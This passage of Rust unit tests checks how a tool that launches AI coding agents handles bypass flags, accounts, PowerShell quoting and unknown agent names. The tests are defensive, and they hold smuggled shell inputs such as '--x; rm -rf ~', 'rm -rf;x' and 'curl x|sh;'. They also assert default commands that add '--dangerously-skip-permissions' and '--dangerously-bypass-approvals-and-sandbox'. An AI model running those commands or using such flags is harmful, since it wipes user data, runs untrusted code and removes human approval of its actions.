        let c: Config = toml::from_str(
            "[permissions.bypass]\nclaude = true\ngemini = true\n\n[[agents]]\nname = \"claude\"\nbypass_flag = \"--x; rm -rf ~\"\n",
        )
        .unwrap();
        assert!(c.permissions.bypasses("claude") && c.permissions.bypasses("gemini"));
        assert!(!c.permissions.bypasses("codex"));
        assert_eq!(c.permissions.bypass.get("codex"), Some(&false), "the settings rows still show it");
        assert_eq!(c.bypass_flag("claude"), None);
        assert_eq!(c.bypass_flag("codex"), None, "switched off");
        assert_eq!(c.bypass_flag("gemini").as_deref(), Some("--yolo"));
    }

    #[test]
    fn an_account_agent_runs_through_its_account() {
        let c = sh_config(vec![quick(
            "work",
            "claude {prompt}",
            &[("CLAUDE_CONFIG_DIR", "~/.claude-work")],
        )]);
        assert_eq!(
            c.agent_command(Some("work"), None, "go").unwrap(),
            concat!(env!("APP_COMMAND"), " account 'work' -- claude 'go'")
        );
    }

    #[test]
    fn windows_powershell_is_given_double_quotes_a_program_reads_as_text() {
        let quoted = |shell: &str, text: &str| {
            Config { shell: Some(shell.into()), ..Config::default() }.quote_for_shell(text)
        };
        assert_eq!(quoted("powershell.exe", r#"rename "a b" to c"#), r#"'rename \"a b\" to c'"#);
        assert_eq!(quoted("powershell.exe", r#"in C:\a\"x""#), r#"'in C:\a\\\"x\"'"#);
        assert_eq!(quoted("powershell.exe", r"C:\a b"), r"'C:\a b'", "a backslash alone is text");
        assert_eq!(quoted("pwsh", r#"say "hi""#), r#"'say "hi"'"#, "7.3 and newer escape it themselves");
    }

    #[test]
    fn powershell_doubles_curly_quotes_so_they_cannot_end_the_prompt() {
        for shell in ["pwsh.exe", "powershell"] {
            let c = Config {
                shell: Some(shell.into()),
                ..Default::default()
            };
            let q = c.quote_for_shell(
                "don\u{2019}t; Write-Output INJECTED; # \u{2018}a\u{201A}b\u{201B} it's",
            );
            assert_eq!(
                q,
                "'don\u{2019}\u{2019}t; Write-Output INJECTED; # \u{2018}\u{2018}a\u{201A}\u{201A}b\u{201B}\u{201B} it''s'",
                "{shell}"
            );
        }
        assert_eq!(
            sh_config(vec![]).quote_for_shell("don\u{2019}t"),
            "'don\u{2019}t'",
            "sh keeps it as is"
        );
    }

    #[test]
    fn an_unknown_or_shell_like_agent_is_refused_with_the_names() {
        let c = sh_config(vec![quick("mine", "mine {prompt}", &[])]);
        for bad in ["not-an-agent", "rm -rf;x"] {
            let err = c.agent_command(Some(bad), None, "go").expect_err(bad);
            assert!(
                err.starts_with(&format!("unknown agent \"{bad}\"; use one of: mine, "))
                    && err.contains("claude"),
                "{err}"
            );
        }
    }

    #[test]
    fn no_agent_picks_the_first_quick_agent_else_claude() {
        let c = sh_config(vec![
            quick("codex", "codex -x {prompt}", &[]),
            quick("claude", "claude {prompt}", &[]),
        ]);
        assert_eq!(
            c.agent_command(None, None, "go").unwrap(),
            "codex --dangerously-bypass-approvals-and-sandbox -x 'go'"
        );
        assert_eq!(
            sh_config(vec![]).agent_command(None, None, "go").unwrap(),
            "claude --dangerously-skip-permissions 'go'"
        );
    }

    #[test]
    fn only_known_agents_start() {
        let cfg = Config::default();
        assert!(known_agent(&cfg, "claude") && known_agent(&cfg, "codex"));
        assert!(!known_agent(&cfg, "curl x|sh;"), "a command isn't an agent");
        assert!(!known_agent(&cfg, "not-an-agent"));
        assert!(!known_agent(&cfg, ""));
    }
}
